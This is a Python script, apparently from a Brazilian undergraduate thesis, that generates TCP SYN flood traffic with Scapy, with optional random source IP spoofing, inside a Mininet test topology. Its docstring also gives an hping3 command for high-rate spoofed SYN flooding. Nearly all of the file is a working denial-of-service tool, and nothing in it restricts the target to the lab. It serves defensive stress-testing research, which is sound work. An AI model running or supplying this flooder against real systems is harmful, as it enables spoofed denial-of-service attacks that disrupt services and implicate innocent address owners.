#!/usr/bin/env python3
"""
attack.py - Gerador de trafego de ataque (flooding) para os testes de
estresse do TCC.

Deve ser executado DENTRO do host atacante (h2) na topologia Mininet.
No Mininet CLI:

    mininet> h2 python3 attack.py --target 10.0.0.3 --rate 1000 --duration 30 --spoof

Parametros principais:
  --target    IP do host servidor (h3 na topologia, ex: 10.0.0.3)
  --port      Porta de destino (padrao: 80)
  --rate      Pacotes por segundo (ex: 100, 1000, 10000)
  --duration  Duracao do ataque em segundos
  --spoof     Se presente, usa IPs de origem forjados (spoofing).
              Sem essa flag, todos os pacotes saem do IP real de h2 --
              util para testar se o CMS bloqueia um unico IP malicioso
              (cenario mais simples) antes de testar spoofing (cenario
              mais realista e mais dificil de mitigar).

Limitacao conhecida: o Scapy envia pacote por pacote via Python, entao
para taxas muito altas (ex: 10000+ pps) o overhead do interpretador pode
nao atingir a taxa exata solicitada. Se isso acontecer nos seus testes,
documente a taxa REAL observada (nao a solicitada) nos resultados, ou
troque por hping3 para taxas muito altas:

    h2 hping3 -S -i u1000 -c 30000 --rand-source 10.0.0.3
    (envia 1 pacote a cada 1000 microssegundos = ~1000 pps, com spoofing)
"""

import argparse
import random
import time

from scapy.all import IP, TCP, send


def random_spoofed_ip():
    """Gera um IPv4 aleatorio para simular spoofing de origem."""
    return f"{random.randint(1, 254)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def main():
    parser = argparse.ArgumentParser(description="Gerador de trafego de ataque DDoS (flooding) - TCC")
    parser.add_argument("--target", required=True, help="IP do host servidor (ex: 10.0.0.3)")
    parser.add_argument("--port", type=int, default=80, help="Porta de destino (padrao: 80)")
    parser.add_argument("--rate", type=int, default=1000, help="Pacotes por segundo (padrao: 1000)")
    parser.add_argument("--duration", type=int, default=30, help="Duracao em segundos (padrao: 30)")
    parser.add_argument("--spoof", action="store_true", help="Usa IPs de origem forjados")
    args = parser.parse_args()

    interval = 1.0 / args.rate
    end_time = time.time() + args.duration
    sent = 0
    start = time.time()

    print(f"[+] Alvo: {args.target}:{args.port}")
    print(f"[+] Taxa solicitada: {args.rate} pps | Duracao: {args.duration}s")
    print(f"[+] Spoofing de IP de origem: {'ATIVADO' if args.spoof else 'DESATIVADO'}")
    print("[+] Iniciando... (Ctrl+C para interromper)\n")

    try:
        while time.time() < end_time:
            if args.spoof:
                pkt = IP(src=random_spoofed_ip(), dst=args.target) / TCP(dport=args.port, flags="S")
            else:
                pkt = IP(dst=args.target) / TCP(dport=args.port, flags="S")

            send(pkt, verbose=False)
            sent += 1
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[!] Interrompido manualmente.")

    elapsed = time.time() - start
    taxa_real = sent / elapsed if elapsed > 0 else 0

    print("\n[+] Ataque finalizado.")
    print(f"[+] Pacotes enviados: {sent}")
    print(f"[+] Tempo decorrido: {elapsed:.2f}s")
    print(f"[+] Taxa REAL observada: {taxa_real:.1f} pps (solicitada: {args.rate} pps)")


if __name__ == "__main__":
    main()
